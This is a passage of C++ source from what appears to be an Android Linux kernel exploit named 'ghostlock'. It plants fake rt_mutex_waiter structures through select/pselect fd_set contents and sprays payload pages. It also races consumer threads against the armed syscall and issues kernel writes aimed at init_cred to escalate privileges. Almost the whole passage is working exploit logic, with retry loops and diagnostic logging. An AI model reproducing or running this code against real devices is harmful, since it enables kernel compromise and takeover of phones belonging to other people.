             * its enqueue writes stay in our own page); mode=spray is the
             * legacy reclaimed-page stamp (GL_SEL_LOCKZERO=0; the crash vector
             * when its base holds mm-template residue). mode=guard means the
             * slot machinery was requested but the candidate failed its
             * sprayed-span check (the safety net, reported not fatal) and the
             * legacy stamp was planted; img_base/img_end are the detected
             * image span (key kept from pass4). */
            pr_info("pselect lock_target mode=%s lock=%016zx fake_lock=%016zx "
                    "tree_pc=%016zx tree_left=%016zx task=%016zx "
                    "lockzero_used=%d img_base=%016zx img_end=%016zx\n",
                    lockslot_ok ? "slot"
                                : (lockzero_target_enabled() ? "guard" : "spray"),
                    (size_t) words[7].value,
                    (size_t) session::g_exploit_session.heap.current.fake_lock,
                    (size_t) words[0].value, (size_t) words[2].value,
                    (size_t) words[6].value,
                    g_lockzero_slots.load(std::memory_order_relaxed),
                    (size_t) img_span.lo, (size_t) img_span.hi);
        } else {
            /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
            struct pselect_waiter_word words[] = {
                {2, 0, "tree_pc"},
                {3, 0, "tree_right"},
                {4, 0, "tree_left"},
                {5, 1, "tree_prio"},
                {6, 0, "tree_deadline"},
                {7, 0, "pi_parent"},
                {8, 0, "pi_right"},
                {9, 0, "pi_left"},
                {10, 1, "pi_prio"},
                {11, 0, "pi_deadline"},
                {12, (session::g_exploit_session.heap.current.fake_task), "task"},
                /* pass6: same evicted lock backing as the compact branch. */
                {13, lock_word, "lock"},
                {14, 3, "wake_state"},
            };
            /* pass5: the 6.6 layout's only address-bearing words. */
            int32_t bad = 0;
            bad |= check_deposit_word("task", words[10].value);
            bad |= check_deposit_word("lock", words[11].value);
            if (bad) return -1;
            for (size_t i = 0; i < std::size(words); i++) {
                struct pselect_waiter_word *w = &words[i];
                /* pass13: unplaceable word aborts the deposit (fail closed). */
                if (pselect_put_waiter_word(context, words_per_set,
                                            w->word, w->value, w->name) != 0) {
                    return -1;
                }
            }
        }
        /* pass13 (PREWALK-CANARY): fail-closed classification of the landing
         * site BEFORE the walk is invited (consumer_go arm / preselect_enter).
         * Order pinned by the plan doc: wrong_region -> slot_recycled ->
         * foreign_neighbor, first failure wins. A bad verdict stamps the
         * mandated [*] CANARY line (+ auxiliary detail) and aborts the attempt
         * here, so deposit_done below implies canary pass and no
         * sched_setattr walk is ever invited on a canary failure. Inputs are
         * pure values + the local plant image (no kernel-read primitive;
         * kTaskSideReaderAvailable stays false). Runs outside the consumer
         * critical section; borrows only session/profile/kernel spans that
         * outlive this call (no ownership transfer, no new resources). */
        {
            walkreplay::CanaryIn cin{};
            cin.landed = sbase;
            cin.img_base = img_span.lo;
            cin.img_end = img_span.hi;
            cin.direct_map_end = kernel::g_direct_map_end;
            cin.plant_buf = session::g_exploit_session.heap.skb_buffer.get();
            cin.plant_len =
                    cin.plant_buf != nullptr ? kernel::SKB_SEND_SIZE : 0;
            cin.payload_delta = plant_delta;
            cin.page_base = sbase;
            cin.slot_armed = lockslot_ok && lockslot != 0;
            if (cin.slot_armed) {
                /* single-source geometry (planter authority), same derivation
                 * as the WAKETASK stash above. */
                cin.slot_va = lockslot;
                cin.slot_node_va =
                        attack::slot_geometry(sbase,
                                              attack::slot_index(sbase, lockslot))
                                .node_va;
            }
            const auto canary_verdict = walkreplay::prewalk_canary(cin);
            char canary_line[walkreplay::kCanaryStampCap];
            (void) walkreplay::canary_stamp_line(canary_line,
                                                 sizeof(canary_line),
                                                 canary_verdict, sbase,
                                                 img_span.hi);
            pr_info("%s\n", canary_line);
            if (!canary_verdict.ok) {
                char canary_detail[walkreplay::kCanaryDetailCap];
                (void) walkreplay::canary_detail_line(
                        canary_detail, sizeof(canary_detail), canary_verdict,
                        cin);
                pr_warning("%s\n", canary_detail);
                return -1;
            }
        }
        support::trial_stage("deposit_done");
        return 0;
    }
} // namespace ghostlock::route

namespace ghostlock::route::select_stack {
    int32_t SelectStackRoute::prepare() noexcept {
        if (!(session::g_exploit_session.heap.current.base) || !(session::g_exploit_session.heap.current.fake_lock) || !
            (session::g_exploit_session.
                heap.current.fake_fops)) {
            pr_warning("pselect route missing kernel page base=%016zx lock=%016zx "
                       "fops=%016zx\n", (session::g_exploit_session.heap.current.base),
                       (session::g_exploit_session.heap.current.fake_lock),
                       (session::g_exploit_session.heap.current.fake_fops));
            return fail(30, 0);
        }
        int32_t fds[2];
        if (pipe(fds) != 0) {
            return fail(31, errno);
        }
        pipe_read.reset(fds[0]);
        pipe_write.reset(fds[1]);

        /* Both routes park on a never-ready timerfd: the waiter must stay stale
     * on the pselect stack for the whole consumer window. */
        block.reset(static_cast<int32_t>(syscall(SYS_timerfd_create, CLOCK_MONOTONIC, TFD_CLOEXEC)));
        if (!block.valid()) {
            pr_warning("pselect timerfd_create failed errno=%d; using pipe read end\n",
                       errno);
            block_borrows_pipe = 1;
        }
        high_read.reset(fcntl(block_fd(), F_DUPFD_CLOEXEC, PSELECT_ROUTE_NFDS + 16));
        if (!high_read.valid()) {
            pr_warning("pselect F_DUPFD read errno=%d\n", errno);
            return fail(32, errno);
        }

        if (route::select_stack_build_fdsets(this) != 0) return fail(37, 0);
        pr_info("pselect route setup shift=%d page=%016zx "
                "fake_lock=%016zx fake_w0=%016zx fake_task=%016zx "
                "in0=%016llx in3=%016llx out0=%016llx ex0=%016llx "
                "ex1=%016llx ex2=%016llx ex3=%016llx\n",
                route::pselect_waiter_shift(this),
                (session::g_exploit_session.heap.current.base), (session::g_exploit_session.heap.current.fake_lock),
                (session::g_exploit_session.heap.current.fake_w0), (session::g_exploit_session.heap.current.fake_task),
                (unsigned long long) route::fdset_get_word(input_set.raw(), 0),
                (unsigned long long) route::fdset_get_word(input_set.raw(), 3),
                (unsigned long long) route::fdset_get_word(output_set.raw(), 0),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 0),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 1),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 2),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 3));
        support::trial_stage("route_setup_done");

        /* The route may replace low fds, including stdout and stderr. */
        route::open_selected_fds(input_set.raw(), output_set.raw(), exception_set.raw(),
                                 high_read.get(), pipe_write.get());
        owned_input_set = input_set;
        owned_output_set = output_set;
        owned_exception_set = exception_set;
        high_read.reset();
        selected_fds_installed = 1;
        return 0;
    }

    route::RouteStatus SelectStackRoute::execute() noexcept {
        struct timespec route_t0;
        clock_gettime(CLOCK_MONOTONIC, &route_t0);

        /* Compact retries rebuild the payload page between attempts (U01/SELECT-01,
     * mirroring upstream 50d2b72): a lost race clobbers the page, so every
     * attempt resprays and re-derives fake_* before rebuilding the fd_sets.
     * The consumer handshake advances consumer_go per attempt so the trigger
     * is seen as a new sequence. */
        const int32_t attempts = layout.compact_waiter.value_or(0) ? 4 : 1;
        int32_t calls_total = 0;
        int32_t successes_total = 0;

        for (int32_t attempt = 1; attempt <= attempts; attempt++) {
            if (route::lockzero_exhausted()) {
                pr_warning("pselect lockzero slot budget exhausted\n");
                (void) fail(36, 0);
                break;
            }
            if (attempt > 1) {
                const uintptr_t rebuilt = support::prepare_good_kernel_page(*request);
                if (!rebuilt || !(session::g_exploit_session.heap.current.fake_lock) ||
                    !(session::g_exploit_session.heap.current.fake_fops)) {
                    pr_warning("pselect retry page prepare failed attempt=%d\n", attempt);
                    (void) fail(35, errno);
                    break;
                }
                if (route::select_stack_build_fdsets(this) != 0) {
                    (void) fail(37, 0);
                    break;
                }
                route::open_selected_fds(input_set.raw(), output_set.raw(),
                                         exception_set.raw(), block_fd(), pipe_write.get());
                owned_input_set = input_set;
                owned_output_set = output_set;
                owned_exception_set = exception_set;
            }

            race->consumer_calls.store(0);
            race->consumer_success.store(0);
            race->consumer_stop.store(0);
            uint32_t delay_usec = route::route_delay_usec(this, attempt);
            race->route_delay_usec.store(delay_usec);
            /* Arm BEFORE the syscall (upstream semantics): the consumer's
             * enter delay (select_enter_delay_us) holds the walk until the
             * pselect has copied the deposit and parked in-kernel; the walk
             * then reads the node while the deposit is live. Arming after
             * the syscall lets the intervening log/restore syscalls on this
             * thread clobber the deepest deposit words (VM-measured §94:
             * word9 survived at +0x38 while pc/left at +0x00 were
             * overwritten by kernel pointers). */
            race->consumer_go.store(attempt);

            /* pass6.2: durable ENTER banner + word snapshot immediately
             * before the armed syscall (owner addendum items 1-3). */
            {
                char stage_tag[64];
                snprintf(stage_tag, sizeof(stage_tag), "preselect_enter#%d",
                         attempt);
                support::trial_stage(stage_tag);
            }
            support::trial_futex_snap("preselect_enter", &race->wait_futex,
                                      &race->target_futex, &race->chain_futex);
            pr_info("pselect pre-select attempt=%d/%d compact=%d +%.0fms "
                    "tag=pselect\n",
                    attempt, attempts, layout.compact_waiter.value_or(0),
                    route::fops_elapsed_ms(&route_t0));
            errno = 0;
            if (layout.compact_waiter.value_or(0)) {
                uint32_t timeout_us = profile.select_timeout_us();
                struct timespec ts = {
                    .tv_sec = timeout_us / 1000000,
                    .tv_nsec = (long) (timeout_us % 1000000) * 1000,
                };
                select_result = pselect(
                    PSELECT_ROUTE_NFDS, input_set.raw(), output_set.raw(),
                    exception_set.raw(), &ts, nullptr);
            } else {
                uint32_t timeout_us = profile.select_timeout_us();
                struct timeval timeout = {
                    .tv_sec = timeout_us / 1000000,
                    .tv_usec = timeout_us % 1000000,
                };
                select_result = select(
                    PSELECT_ROUTE_NFDS, input_set.raw(), output_set.raw(),
                    exception_set.raw(), &timeout);
            }
            select_errno = errno;
            /* pass6.3 R2: uniform post-call audit immediately after the armed
             * syscall returned (pair shares tag=pselect with the enter line). */
            pr_info("SYSPOST tag=pselect ret=%d errno=%d t=%lldus\n",
                    select_result, select_errno, support::trial_now_us());
            route::restore_standard_io(stdio_backup);
            pr_info("pselect post-select attempt=%d/%d compact=%d +%.0fms ret=%d "
                    "errno=%d\n",
                    attempt, attempts, layout.compact_waiter.value_or(0),
                    route::fops_elapsed_ms(&route_t0), select_result,
                    select_errno);
            /* pass6.2: durable RETURN banner + word snapshot immediately after
             * the armed syscall returned (ret/errno on the line above). */
            {
                char stage_tag[64];
                snprintf(stage_tag, sizeof(stage_tag), "preselect_return#%d",
                         attempt);
                support::trial_stage(stage_tag);
            }
            support::trial_futex_snap("preselect_return", &race->wait_futex,
                                      &race->target_futex, &race->chain_futex);
            race->consumer_go.store(0);

            const int32_t calls = race->consumer_calls.load();
            const int32_t successes = race->consumer_success.load();
            calls_total += calls;
            successes_total += successes;
            if (calls > 0 && successes > 0) {
                status.code = ROUTE_OK;
                status.step = 0;
                status.error_number = 0;
                break;
            }
            (void) fail(33, select_errno);
        }
        calls = calls_total;
        successes = successes_total;
        return status;
    }
} // namespace ghostlock::route::select_stack

namespace ghostlock::route {
    route::RouteStatus do_pselect_fake_lock_route(const memory::WriteRequest *request) {
        /* U01/SELECT-01: SelectStackRoute::execute() now retries compact routes
     * four times, rebuilding the payload page and fd_sets per attempt and
     * advancing the consumer handshake. The delay ladder and the attempt
     * count stay native-side until a Select device can validate a
     * profile-schema extension; the profile still owns the timeout. */
        select_stack::SelectStackRoute context(
            &session::g_exploit_session.race, request, session::g_exploit_session.profile,
            session::g_exploit_session.profile.select_stack_layout(),
            standard_io_backup);
        const route::RouteStatus status = run_route_lifecycle(context);
        if (context.status.code == ROUTE_DIRTY_FAILURE &&
            context.status.step == 34) {
            pr_error("pselect consumer still inflight; leaking route fds\n");
        }

        pr_info("pselect route done calls=%d success=%d status=%d clean=%d/%d "
                "step=%d errno=%d\n", context.calls, context.successes,
                context.status.code, context.status.userspace_clean,
                context.status.kernel_disarmed, context.status.step,
                context.status.error_number);
        return status;
    }

    /* pass12 (PR#960 fix 2): SelectPolicy W2b repair hooks - same contract as
     * MulticastPolicy: the compact select waiter also writes target+8, so
     * init_cred+8 is repaired with a prebuilt payload before the child is
     * released. Definitions live here because they are Android-only. */
    bool SelectPolicy::w2_fast_repair_prebuild(
        session::ExploitSession &exploit_session) noexcept {
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        (exploit_session.heap.current.base) =
                support::prepare_good_kernel_page(repair_request);
        if (!(exploit_session.heap.current.base) || !support::stash_prebuilt_page()) {
            pr_warning("W2 fast repair prebuild failed\n");
            support::discard_prebuilt_page();
            return false;
        }
        pr_info("W2 fast repair payload prebuilt (select)\n");
        return true;
    }

    bool SelectPolicy::w2_fast_repair_activate(
        session::ExploitSession &exploit_session) noexcept {
        if (!support::activate_prebuilt_page()) {
            pr_warning("W2 fast repair activation failed\n");
            return false;
        }
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        /* pass5 invariant kept for the select route: this caller fires the
         * route directly, bypassing attack_write - classify the repair target
         * here too (init_cred+8 is an image anchor, so a proof-free verdict
         * must be image; the active stage proof is left untouched for the
         * funnels that run after this route). */
        const attack::WriteTargetVerdict verdict = exploit_session.classify_write(
            repair_request.target, sizeof(uint64_t), attack::WriteTargetProof{});
        if (!verdict.allowed) {
            pr_warning("W2b repair mode=abort va=%016zx class=%s reason=%s\n",
                       (size_t) repair_request.target, verdict.klass,
                       verdict.reason);
            return false;
        }
        /* pass5 INSTRUMENT: this write never reaches attack_write, so it
         * carries its own write-map line. */
        pr_info("W2b repair va=%016zx len=%zu class=%s\n",
                (size_t) repair_request.target, sizeof(uint64_t),
                verdict.klass);
        pr_info("W2b: firing prebuilt init_cred+8 repair (select)\n");
        exploit_session.race.fast_repair.store(1);
        const Status repaired = race::run_main_route_threads(repair_request);
        exploit_session.race.fast_repair.store(0);
        if (!repaired) {
            pr_warning("W2 fast repair route failed\n");
            return false;
        }
        return true;
    }
} // namespace ghostlock::route
#endif // __ANDROID__


